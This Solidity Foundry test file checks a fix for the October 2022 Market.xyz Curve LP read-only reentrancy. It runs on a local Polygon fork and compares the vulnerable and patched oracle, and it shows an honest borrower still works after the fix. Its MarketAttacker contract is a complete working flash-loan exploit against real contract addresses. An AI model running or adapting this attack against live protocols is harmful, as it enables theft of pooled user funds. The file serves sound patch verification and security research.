// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.17;

import "forge-std/Test.sol";
import {
    Liquidator,
    CErc20Interface,
    ICErc20Delegate,
    BeefyVault,
    IUnitroller,
    IERC20,
    WETH9,
    ILendingPool,
    IBalancerVault,
    ICurvePool,
    IRouter,
    Uni_Router_V3
} from "./Market_exp.sol";

// Patch verification for the Market.xyz (Oct 2022) Curve LP read-only reentrancy.
//
// The fix (patch/fix.diff): CurvePoolOracle._price() values the Curve LP token with the
// pool's cached `virtual_price` instead of the live `get_virtual_price()`. The live view is
// recomputed from the pool's D and the LP totalSupply and is ~6x too high when read from the
// receive() callback inside remove_liquidity (totalSupply already burned, D not yet reduced);
// the cached value is only written by the pool once its state is consistent. The patched
// runtime in patch/runtime/<address>.hex is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2022-10-Market_exp --match-path test/Market_patch.sol -vv

address constant CURVE_LP_ORACLE = 0x75a06C8e0E4a8C5B1677A3E5c4e57bFED1c21022;

interface ICryptoPoolViews {
    function get_virtual_price() external view returns (uint256);
    function virtual_price() external view returns (uint256);
}

interface IMasterOracle {
    function getUnderlyingPrice(address cToken) external view returns (uint256);
}

interface IComptrollerViews {
    function oracle() external view returns (address);
    function getAccountLiquidity(address account) external view returns (uint256, uint256, uint256);
}

abstract contract MarketAddrs {
    WETH9 internal constant WMATIC = WETH9(0x0d500B1d8E8eF31E21C99d1Db9A6444d3ADf1270);
    IERC20 internal constant stMATIC = IERC20(0x3A58a54C066FdC0f2D55FC9C89F0415C92eBf3C4);
    ILendingPool internal constant aaveLendingPool = ILendingPool(0x8dFf5E27EA6b7AC08EbFdf9eB090F32ee9a30fcf);
    IBalancerVault internal constant balancerVault = IBalancerVault(0xBA12222222228d8Ba445958a75a0704d566BF2C8);
    ICurvePool internal constant vyperContract = ICurvePool(0xFb6FE7802bA9290ef8b00CA16Af4Bc26eb663a28);
    IERC20 internal constant stMATIC_f = IERC20(0xe7CEA2F6d7b120174BF3A9Bc98efaF1fF72C997d);
    BeefyVault internal constant beefyVault = BeefyVault(0xE0570ddFca69E5E90d83Ea04bb33824D3BbE6a85);
    IUnitroller internal constant unitroller = IUnitroller(0x627742AaFe82EB5129DD33D237FF318eF5F76CBC);
    IRouter internal constant router = IRouter(0xa5E0829CaCEd8fFDD4De3c43696c57F7D7A678ff);
    Uni_Router_V3 internal constant routerV3 = Uni_Router_V3(0xf5b509bB0909a69B1c207E495f687a596C168E12);
    CErc20Interface internal constant mooMarket = CErc20Interface(0x570Bc2b7Ad1399237185A27e66AEA9CfFF5F3dB8);
    ICErc20Delegate internal constant mMAI = ICErc20Delegate(0x3dC7E6FF0fB79770FA6FB05d1ea4deACCe823943);
    IERC20 internal constant miMATIC = IERC20(0xa3Fa99A148fA48D14Ed51d610c367C61876997F1);
    IERC20 internal constant USDC = IERC20(0x2791Bca1f2de4661ED88A30C99A7a9449Aa84174);

    function _collateralPrice() internal view returns (uint256) {
        return IMasterOracle(IComptrollerViews(address(unitroller)).oracle()).getUnderlyingPrice(address(mooMarket));
    }
}

/// The DeFiHackLabs attack from test/Market_exp.sol (MarketExploitTest), moved into its own
/// contract unchanged so it can run against both versions of the oracle.
contract MarketAttacker is MarketAddrs {
    function run() external {
        address[] memory assets = new address[](1);
        assets[0] = address(WMATIC);
        uint256[] memory amounts = new uint256[](1);
        amounts[0] = 15_419_963 ether;
        uint256[] memory modes = new uint256[](1);
        modes[0] = 0;
        aaveLendingPool.flashLoan(address(this), assets, amounts, modes, address(this), "", 0);
    }

    function executeOperation(address[] memory, uint256[] memory, uint256[] memory, address, bytes memory)
        external
        returns (bool)
    {
        address[] memory tokens = new address[](2);
        tokens[0] = address(WMATIC);
        tokens[1] = address(stMATIC);
        uint256[] memory amountsBalancer = new uint256[](2);
        amountsBalancer[0] = 34_580_036 ether;
        amountsBalancer[1] = 19_664_260 ether;
        balancerVault.flashLoan(address(this), tokens, amountsBalancer, "");
        WMATIC.approve(address(aaveLendingPool), type(uint256).max);
        return true;
    }

    function receiveFlashLoan(IERC20[] memory, uint256[] memory, uint256[] memory, bytes memory) external {
        // _exploit()
        WMATIC.approve(address(vyperContract), type(uint256).max);
        stMATIC.approve(address(vyperContract), type(uint256).max);
        vyperContract.add_liquidity([uint256(19_664_260 ether), uint256(49_999_999 ether)], 0);
        address[] memory market = new address[](1);
        market[0] = address(mooMarket);
        unitroller.enterMarkets(market);
        stMATIC_f.approve(address(beefyVault), type(uint256).max);
        beefyVault.deposit(90_000 ether);
        beefyVault.approve(address(mooMarket), type(uint256).max);
        mooMarket.mint(beefyVault.balanceOf(address(this)));
        vyperContract.remove_liquidity(stMATIC_f.balanceOf(address(this)), [uint256(0), uint256(0)], true);

        // _liquidate()
        Liquidator liquidator = new Liquidator();
        miMATIC.transfer(address(liquidator), miMATIC.balanceOf(address(this)));
        liquidator.liquidate(address(this));
        beefyVault.withdrawAll();
        vyperContract.remove_liquidity(stMATIC_f.balanceOf(address(this)), [uint256(0), uint256(0)], true);

        // _sellAll()
        WMATIC.deposit{value: address(this).balance}();
        miMATIC.approve(address(router), type(uint256).max);
        address[] memory path = new address[](3);
        path[0] = address(miMATIC);
        path[1] = address(USDC);
        path[2] = address(WMATIC);
        router.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            miMATIC.balanceOf(address(this)), 0, path, address(this), type(uint256).max
        );
        WMATIC.approve(address(routerV3), type(uint256).max);
        routerV3.exactInputSingle(
            Uni_Router_V3.ExactInputSingleParams({
                tokenIn: address(WMATIC),
                tokenOut: address(stMATIC),
                deadline: type(uint256).max,
                recipient: address(this),
                amountIn: 1355 ether,
                amountOutMinimum: 0,
                sqrtPriceLimitX96: 0
            })
        );

        stMATIC.transfer(address(balancerVault), 19_664_260 ether);
        WMATIC.transfer(address(balancerVault), 34_580_036 ether);
    }

    receive() external payable {
        mMAI.borrow(250_000 ether);
    }
}

/// The first half of the attack (LP + collateral + remove_liquidity re-entry) funded with dealt
/// tokens instead of flash loans, recording what the re-entrant borrow sees. No liquidation.
contract ReentrantBorrowProbe is MarketAddrs {
    bool private inCallback;
    uint256 public livePrice; // pool.get_virtual_price() inside the callback
    uint256 public cachedPrice; // pool.virtual_price() inside the callback
    uint256 public collateralPriceInCallback; // master oracle price of the collateral cToken
    uint256 public borrowError; // Compound error code returned by borrow (0 = success)
    uint256 public maiBorrowed;

    function run() external {
        WMATIC.approve(address(vyperContract), type(uint256).max);
        stMATIC.approve(address(vyperContract), type(uint256).max);
        vyperContract.add_liquidity([uint256(19_664_260 ether), uint256(49_999_999 ether)], 0);
        address[] memory market = new address[](1);
        market[0] = address(mooMarket);
        unitroller.enterMarkets(market);
        stMATIC_f.approve(address(beefyVault), type(uint256).max);
        beefyVault.deposit(90_000 ether);
        beefyVault.approve(address(mooMarket), type(uint256).max);
        mooMarket.mint(beefyVault.balanceOf(address(this)));
        inCallback = true;
        vyperContract.remove_liquidity(stMATIC_f.balanceOf(address(this)), [uint256(0), uint256(0)], true);
        inCallback = false;
    }

    receive() external payable {
        if (!inCallback) return;
        livePrice = ICryptoPoolViews(address(vyperContract)).get_virtual_price();
        cachedPrice = ICryptoPoolViews(address(vyperContract)).virtual_price();
        collateralPriceInCallback = _collateralPrice();
        borrowError = mMAI.borrow(250_000 ether);
        maiBorrowed = miMATIC.balanceOf(address(this));
    }
}

/// An honest borrower: LP -> Beefy -> collateral -> borrow MAI, no callbacks.
contract HonestBorrower is MarketAddrs {
    function depositAndBorrow(uint256 wmaticIn, uint256 maiAmount) external returns (uint256 err) {
        WMATIC.approve(address(vyperContract), type(uint256).max);
        vyperContract.add_liquidity([uint256(0), wmaticIn], 0);
        address[] memory market = new address[](1);
        market[0] = address(mooMarket);
        unitroller.enterMarkets(market);
        stMATIC_f.approve(address(beefyVault), type(uint256).max);
        beefyVault.deposit(stMATIC_f.balanceOf(address(this)));
        beefyVault.approve(address(mooMarket), type(uint256).max);
        require(mooMarket.mint(beefyVault.balanceOf(address(this))) == 0, "mint failed");
        err = mMAI.borrow(maiAmount);
    }

    receive() external payable {}
}

contract MarketPatchTest is Test, MarketAddrs {
    // CREATE2: the fork state already has code at this test contract's first CREATE address.
    bytes32 constant SALT = keccak256("market-patch");
    address constant GAUGE_IMPL = 0x9336DA074c4f585a8B59A8C2B77a32b630cde5A1;
    address constant POOL_IMPL = 0x5bcA7dDF1bcccB2eE8e46c56bfc9d3CDC77262bC;
    string constant PATCHED_RUNTIME = "patch/runtime/0x75a06c8e0e4a8c5b1677a3e5c4e57bfed1c21022.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8549", 34_716_800);
        vm.label(CURVE_LP_ORACLE, "CurvePoolOracle");
        vm.label(address(vyperContract), "CurveStMaticPool");
        vm.label(address(mMAI), "mMAI");
        _repairForkCode();
    }

    /// Fork-state repair. anvil_state.json stores some contracts' runtime code with spurious
    /// trailing zero bytes (checked against eth_getCode on Polygon: every byte before the padding
    /// matches the deployed code). Vyper reads `immutable` values relative to CODESIZE, so the
    /// padded copies read garbage:
    /// - the Curve child-gauge implementation (10,468 bytes deployed, 10,483 in the dump) reverts
    ///   in user_checkpoint(), so Beefy's deposit() fails before the exploit starts (this is why
    ///   test/Market_exp.sol fails under run_poc.sh; the Playground applies the same repair via
    ///   codeOverrides in the PoC config);
    /// - the Curve pool implementation (23,818 bytes deployed, 23,836 in the dump) misreads its
    ///   WETH20 immutable, so remove_liquidity(use_eth=true) pays WMATIC as an ERC-20 and never
    ///   calls the attacker's receive().
    /// The repair cuts the padding (and refuses to touch anything that is not zero padding).
    function _repairForkCode() internal {
        _trimPadding(GAUGE_IMPL, 10_468, 10_483);
        _trimPadding(POOL_IMPL, 23_818, 23_836);
    }

    function _trimPadding(address target, uint256 deployedLen, uint256 dumpedLen) internal {
        bytes memory code = target.code;
        if (code.length != dumpedLen) return;
        for (uint256 i = deployedLen; i < dumpedLen; i++) {
            require(code[i] == 0x00, "unexpected code tail");
        }
        assembly {
            mstore(code, deployedLen)
        }
        vm.etch(target, code);
    }

    function _applyPatch() internal {
        vm.etch(CURVE_LP_ORACLE, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _probe() internal returns (ReentrantBorrowProbe probe) {
        probe = new ReentrantBorrowProbe{salt: SALT}();
        vm.deal(address(this), 50_000_000 ether);
        WMATIC.deposit{value: 49_999_999 ether}();
        WMATIC.transfer(address(probe), 49_999_999 ether);
        deal(address(stMATIC), address(probe), 19_664_260 ether);
        probe.run();
    }

    /// Control: on the original oracle the same attack nets ~172,389 WMATIC.
    function test_vulnerable_exploitProfits() public {
        uint256 maiInMarket = miMATIC.balanceOf(address(mMAI));
        MarketAttacker attacker = new MarketAttacker{salt: SALT}();
        attacker.run();
        uint256 profit = WMATIC.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker WMATIC profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: MAI taken from mMAI", maiInMarket - miMATIC.balanceOf(address(mMAI)), 18);
        assertGt(profit, 170_000 ether, "vulnerable oracle should let the attack profit");
    }

    /// Control: on the original oracle the re-entrant 250,000 MAI borrow is approved.
    function test_vulnerable_reentrantBorrowApproved() public {
        uint256 priceBefore = _collateralPrice();
        ReentrantBorrowProbe probe = _probe();
        emit log_named_decimal_uint("vulnerable: collateral price before", priceBefore, 18);
        emit log_named_decimal_uint("vulnerable: collateral price in callback", probe.collateralPriceInCallback(), 18);
        emit log_named_decimal_uint("vulnerable: get_virtual_price in callback", probe.livePrice(), 18);
        emit log_named_decimal_uint("vulnerable: virtual_price (cached) in callback", probe.cachedPrice(), 18);
        emit log_named_decimal_uint("vulnerable: MAI borrowed", probe.maiBorrowed(), 18);
        assertEq(probe.borrowError(), 0, "borrow succeeds");
        assertEq(probe.maiBorrowed(), 250_000 ether);
        assertGt(probe.collateralPriceInCallback(), priceBefore * 5, "collateral priced ~6x too high");
    }

    /// The patched oracle: the same attack reverts and nothing leaves the mMAI market.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 maiInMarket = miMATIC.balanceOf(address(mMAI));
        MarketAttacker attacker = new MarketAttacker{salt: SALT}();
        vm.expectRevert(bytes("liquidate failed"));
        attacker.run();
        emit log_named_decimal_uint("patched: MAI in mMAI after", miMATIC.balanceOf(address(mMAI)), 18);
        assertEq(miMATIC.balanceOf(address(mMAI)), maiInMarket, "mMAI keeps its MAI");
        assertEq(WMATIC.balanceOf(address(attacker)), 0, "attacker gains nothing");
        assertEq(miMATIC.balanceOf(address(attacker)), 0, "attacker holds no MAI");
    }

    /// The patched oracle prices the collateral at its real value inside the callback, so the
    /// re-entrant 250,000 MAI borrow is rejected (Compound error code, no MAI sent).
    function test_patched_reentrantBorrowRejected() public {
        _applyPatch();
        uint256 priceBefore = _collateralPrice();
        ReentrantBorrowProbe probe = _probe();
        emit log_named_decimal_uint("patched: collateral price before", priceBefore, 18);
        emit log_named_decimal_uint("patched: collateral price in callback", probe.collateralPriceInCallback(), 18);
        emit log_named_decimal_uint("patched: get_virtual_price in callback", probe.livePrice(), 18);
        emit log_named_decimal_uint("patched: virtual_price (cached) in callback", probe.cachedPrice(), 18);
        emit log_named_uint("patched: borrow error code", probe.borrowError());
        assertGt(probe.livePrice(), probe.cachedPrice() * 5, "the live view is still inflated in the callback");
        assertTrue(probe.borrowError() != 0, "borrow rejected");
        assertEq(probe.maiBorrowed(), 0, "no MAI borrowed");
        assertApproxEqRel(probe.collateralPriceInCallback(), priceBefore, 0.01e18, "collateral priced at its real value");
    }

    /// The patched oracle still prices the collateral as before outside a callback, and an honest
    /// user can supply it and borrow MAI.
    function test_patched_honestBorrowStillWorks() public {
        uint256 priceOriginal = _collateralPrice();
        _applyPatch();
        uint256 pricePatched = _collateralPrice();
        emit log_named_decimal_uint("original oracle: collateral price", priceOriginal, 18);
        emit log_named_decimal_uint("patched oracle:  collateral price", pricePatched, 18);
        assertApproxEqRel(pricePatched, priceOriginal, 0.01e18, "same price outside reentrancy");

        HonestBorrower user = new HonestBorrower{salt: SALT}();
        vm.deal(address(this), 100_000 ether);
        WMATIC.deposit{value: 100_000 ether}();
        WMATIC.transfer(address(user), 100_000 ether);
        uint256 err = user.depositAndBorrow(100_000 ether, 1_000 ether);
        (, uint256 liquidity, uint256 shortfall) = IComptrollerViews(address(unitroller)).getAccountLiquidity(address(user));
        emit log_named_decimal_uint("honest user: MAI borrowed", miMATIC.balanceOf(address(user)), 18);
        emit log_named_decimal_uint("honest user: remaining liquidity", liquidity, 18);
        assertEq(err, 0, "borrow succeeds");
        assertEq(miMATIC.balanceOf(address(user)), 1_000 ether);
        assertEq(shortfall, 0);
    }
}
